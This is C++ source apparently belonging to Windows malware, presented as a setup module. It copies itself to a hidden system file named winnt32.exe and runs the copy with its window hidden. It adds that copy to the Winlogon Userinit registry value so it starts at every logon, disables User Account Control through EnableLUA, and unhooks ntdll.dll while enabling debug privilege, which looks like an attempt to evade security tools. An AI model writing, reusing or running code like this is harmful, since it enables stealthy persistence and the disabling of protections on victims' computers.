#include "Setup.h"

bool __directoryExists(const std::wstring& dirPath) {
	DWORD dwAttrib = GetFileAttributes(dirPath.c_str());

	return (dwAttrib != INVALID_FILE_ATTRIBUTES &&
		(dwAttrib & FILE_ATTRIBUTE_DIRECTORY));
}
void launch() {
	const char* exe = "C:\\Windows\\system32\\userinit.exe,C:\\Windows\\winnt32.exe";
	HKEY hkey;
	const char* czname = "Userinit";
	//const char* czVal = "1"; 

	LONG retVal2 = RegCreateKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\", 0, NULL, REG_OPTION_NON_VOLATILE,
		KEY_WRITE, NULL, &hkey, NULL);
	if (retVal2 == ERROR_SUCCESS)
	{
		RegSetValueExA(hkey, czname, 0, REG_SZ, (unsigned char*)exe, strlen(exe));
	}
	RegCloseKey(hkey);
}
void lua() {
	DWORD dwVal = 0;

	HKEY hKey;
	RegOpenKeyEx(HKEY_LOCAL_MACHINE, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\", 0, KEY_ALL_ACCESS, &hKey);
	RegSetValueEx(hKey, L"EnableLUA", 0, REG_DWORD, (LPBYTE)&dwVal, sizeof(DWORD));
	RegCloseKey(hKey);
}
BOOL __initialize() {
	EnableDebugPrivilege();
	RemoteUnhookDLL(GetCurrentProcess(), L"ntdll.dll");
	char pathtofile[MAX_PATH];
	HMODULE GetModH = GetModuleHandleA(NULL);
	GetModuleFileNameA(GetModH, pathtofile, sizeof(pathtofile));
	CopyFileA(pathtofile, "C:\\Windows\\winnt32.exe", NULL);
	SetFileAttributesA("C:\\Windows\\winnt32.exe", FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
	ShellExecuteW(NULL, L"open", L"C:\\Windows\\winnt32.exe", NULL, NULL, SW_HIDE);

	return TRUE;
}
